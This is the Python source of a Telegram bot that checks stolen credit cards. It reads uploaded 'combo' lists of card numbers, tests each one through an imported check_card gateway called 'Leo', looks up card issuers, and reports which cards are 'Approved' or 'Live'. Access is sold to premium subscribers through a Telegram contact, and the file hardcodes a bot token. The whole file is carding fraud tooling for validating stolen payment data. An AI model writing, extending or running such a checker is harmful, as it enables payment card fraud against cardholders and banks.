import requests
import re
import telebot
import os
import time
from telebot import *
from Leo import *
from colorama import Fore

sto = {"stop": False}
token = "7224077976:AAGZsXqSqR3wgA43tGGNYU3aqUsL7qX3Ciw"
id = 1867486900
bot = telebot.TeleBot(token, parse_mode="HTML")

def info(card):
    while True:
        response = requests.get('https://bins.antipublic.cc/bins/' + card[:6])
        
        if 'not found' in response.text:
            return ("------", "------", "------", "------", "------", "------")
        elif 'Cloudflare' in response.text:
            time.sleep(1)
            continue
        elif response.status_code == 200:
            break

    if response.status_code == 200:
        data = ['brand', 'type', 'level', 'bank', 'country_name', 'country_flag']
        result = []
        
        for field in data:
            try:
                result.append(response.json()[field])
            except:
                result.append("------")  
    
        return tuple(result)
    else:
        return ("------", "------", "------", "------", "------", "------")

@bot.message_handler(commands=["start"])
def start(message):
    bot.send_message(message.chat.id, f'''
• Send Your Combo !'''.format(message.chat.first_name), reply_markup=telebot.types.InlineKeyboardMarkup())
 
@bot.message_handler(commands=["stop"])
def stop(message):
    sto.update({"stop": True})
    bot.reply_to(message, 'DONE STOP CHECK ')

@bot.message_handler(content_types=["document"])
def main(message):
    first_name = message.from_user.first_name
    last_name = message.from_user.last_name
    name = f"{first_name} {last_name}"
    risk = 0
    last = 0
    inf2 = 0
    bad = 0
    nok = 0
    ok = 0
    ko = (bot.reply_to(message, f'''Preparing...''').message_id)
    ee = bot.download_file(bot.get_file(message.document.file_id).file_path)
    with open("combo.txt", "wb") as w:
        w.write(ee)
    print(message.chat.id)
    sto.update({"stop": False})
    if message.chat.id == id:
        with open("combo.txt") as file:
            lino = file.readlines()
            lino = [line.rstrip() for line in lino]
            total = len(lino)
            for cc in lino:
                if sto["stop"]:
                    break
 
                bin_info = info(cc)
                ii = f"{bin_info[0]}-{bin_info[1]}-{bin_info[2]}".upper() if bin_info[0] != "------" else "----------"
                bank = bin_info[3].upper() if bin_info[3] != "------" else "--------"
                do = f"{bin_info[4]} {bin_info[5]}" if bin_info[4] != "------" else "-----------"
                
                mes = types.InlineKeyboardMarkup(row_width=1)
                lucifer1 = types.InlineKeyboardButton(f"• {cc} •", callback_data='u8')
                res = types.InlineKeyboardButton(f"• {last} •", callback_data='u1')
                lucifer3 = types.InlineKeyboardButton(f"• Approved ✅ : [ {ok} ] •", callback_data='u2')
                inf = types.InlineKeyboardButton(f"• CCN ❎ : [ {inf2} ] •", callback_data='u2')
                lucifer4 = types.InlineKeyboardButton(f"• Declined ❌  : [ {bad} ] •", callback_data='u1')
                risk2 = types.InlineKeyboardButton(f"•  Unknown 💤 : [ {risk} ] •", callback_data='u1')
                lucifer5 = types.InlineKeyboardButton(f"• Total 🔥  : [ {total} ] •", callback_data='u1')
                mes.add(lucifer1, res, lucifer3, inf, lucifer4, risk2, lucifer5)
                bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text=f'''ᗷOT ᗷY : @Mohamed_Was_Here
TO ՏTOᑭ ᑕᕼᗴᑕK Տᗴᑎᗪ /stop''', parse_mode='markdown', reply_markup=mes)
                
                try:
                    last = str(check_card(cc))
                except Exception as e:
                    print(e)
                    try:
                        last = str(check_card(cc))
                    except Exception as e:
                        print(e)
                        bot.reply_to(message, f"-> {cc} » Error ")
                
                if "risk" in last:
                    risk += 1
                    print(Fore.YELLOW + cc + "->" + Fore.CYAN + last)      
                if "Status code 2010: Card Issuer Declined CVV (C2 : CVV2 DECLINED)" in last:
                    inf2 += 1
                    respo = f'''
⦏ Approved ✅ ⦐ 

Card ⇾  <code>{cc}</code>
Gateway  ⇾ Leo
Response ⇾ {last}
Bin ⇾ {ii}
Bank ⇾ {bank}
Country ⇾ {do}

Bot By ⇾ @r_e_a
'''
                    print(Fore.YELLOW + cc + "->" + Fore.GREEN + last)
                    bot.reply_to(message, respo)
                elif "live" in last or "Approved" in last or "Live" in last:
                    ok += 1
                    respo = f'''
⦏ Approved ✅ ⦐ 

Card ⇾  <code>{cc}</code>
Gateway  ⇾ Leo
Response ⇾ {last}
Bin ⇾ {ii}
Bank ⇾ {bank}
Country ⇾ {do}

Bot By ⇾ @r_e_a
'''
                    print(Fore.YELLOW + cc + "->" + Fore.GREEN + last)
                    bot.reply_to(message, respo)
                else:
                    bad += 1
                    print(Fore.YELLOW + cc + "->" + Fore.RED + last)
        
        if not sto["stop"]:
            bot.reply_to(message, 'ძ᥆ꪀᥱ ᥴɦᥱᥴƙ ᥲᥣᥣ ᥴᥴ 👻🧸')
    else:
        bot.reply_to(message, 'Contact Owner To Use This Bot.')

@bot.message_handler(commands=["chk"])
def chk(message):
    found = 'unpr'
    chat_id = message.chat.id
    with open("premium.txt", "r") as file:
        for line in file:
            if str(chat_id) in line.strip():
                found = 'pro'
    
    if not 'pro' in found:
        keyboard = types.InlineKeyboardMarkup()
        contact_button = types.InlineKeyboardButton(text="- 𝗠𝗼𝗵𝗮𝗺𝗲𝗱 𝗛𝗮𝗺𝗱𝘆 .", url="https://t.me/r_e_a")
        keyboard.add(contact_button)
        
        bot.send_message(chat_id=message.chat.id, text='''𝖢𝗈𝗇𝗍𝖺𝖼𝗍 @r_e_a 𝗍𝗈 𝗌𝗎𝖻𝗌𝖼𝗋𝗂𝖻𝖾 .''', reply_markup=keyboard)
        return
    
    cc = message.text.replace('/chk ', '')
    
    # Get BIN info using anti public.cc
    bin_info = info(cc)
    bank = bin_info[3].upper() if bin_info[3] != "------" else "unknown"
    emj = bin_info[5] if bin_info[5] != "------" else "unknown"
    cn = bin_info[4] if bin_info[4] != "------" else "unknown"
    dicr = bin_info[0] if bin_info[0] != "------" else "unknown"
    typ = bin_info[1] if bin_info[1] != "------" else "unknown"
    
    ko = (bot.reply_to(message, "𝙥𝙡𝙚𝙖𝙨𝙚 𝙬𝙖𝙞𝙩 , 𝙞'𝙢 𝙘𝙝𝙚𝙘𝙠𝙞𝙣𝙜 𝙮𝙤𝙪𝙧 𝙘𝙖𝙧𝙙 ...").message_id)
    
    msg = f'''⦏ Approved ✅ ⦐ 

Card ⇾  <code>{cc}</code>
Gateway  ⇾ Leo
Response ⇾ Approved
Bin ⇾ {cc[:6]} - {dicr} - {typ}
Bank ⇾ {bank}
Country ⇾ {cn} - {emj}

Bot By ⇾ @r_e_a'''
    
    msgu = f'''⦏ Approved ✅ ⦐ 

Card ⇾  <code>{cc}</code>
Gateway  ⇾ Leo
Response ⇾ Approved
Bin ⇾ {cc[:6]} - {dicr} - {typ}
Bank ⇾ {bank}
Country ⇾ {cn} - {emj}

Bot By ⇾ @r_e_a'''
    
    time.sleep(2)
    try:
        last = str(check_card(cc))
    except Exception as e:
        print(e)
        bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text='Sorry, the server took too long to respond. Please try again later.')
        return
    
    if "Insufficient Funds" in last:
        bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text=msgu)
    elif "live" in last or "Approved" in last or "Live" in last:
        bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text=msg)
    else:
        msg2 = f'''⦏ Declined ❌ ⦐ 

Card ⇾  <code>{cc}</code>
Gateway  ⇾ Leo
Response ⇾ {last}
Bin ⇾ {cc[:6]} - {dicr} - {typ}
Bank ⇾ {bank}
Country ⇾ {cn} - {emj}

Bot By ⇾ @r_e_a'''
        print(Fore.YELLOW + cc + "➜" + Fore.RED + last)
        bot.edit_message_text(chat_id=message.chat.id, message_id=ko, text=msg2)

@bot.message_handler(commands=["restart"])
def restart(message):
    try:
        os.remove('start.start')
        bot.reply_to(message, " 𝙩𝙝𝙚 𝙗𝙤𝙩 𝙝𝙖𝙨 𝙗𝙚𝙚𝙣 𝙧𝙚𝙨𝙩𝙖𝙧𝙩𝙚𝙙✅")
    except:
        bot.reply_to(message, "error")

@bot.message_handler(commands=["add"])
def add(message):
    chat_id = message.from_user.id
    if chat_id == 6898845629:
        id = message.text.replace("/add ", "")
        with open("premium.txt", "a+") as file:
            file.writelines('\n' + id)
        bot.reply_to(message, "𝙨𝙪𝙘𝙘𝙚𝙨𝙨𝙛𝙪𝙡𝙡𝙮 𝙖𝙙𝙙𝙚𝙙 𝙩𝙤 𝙥𝙧𝙚𝙢𝙞𝙪𝙢 𝙪𝙨𝙚𝙧𝙨 💸✅")

print("STARTED BOT [@r_e_a]")
bot.infinity_polling()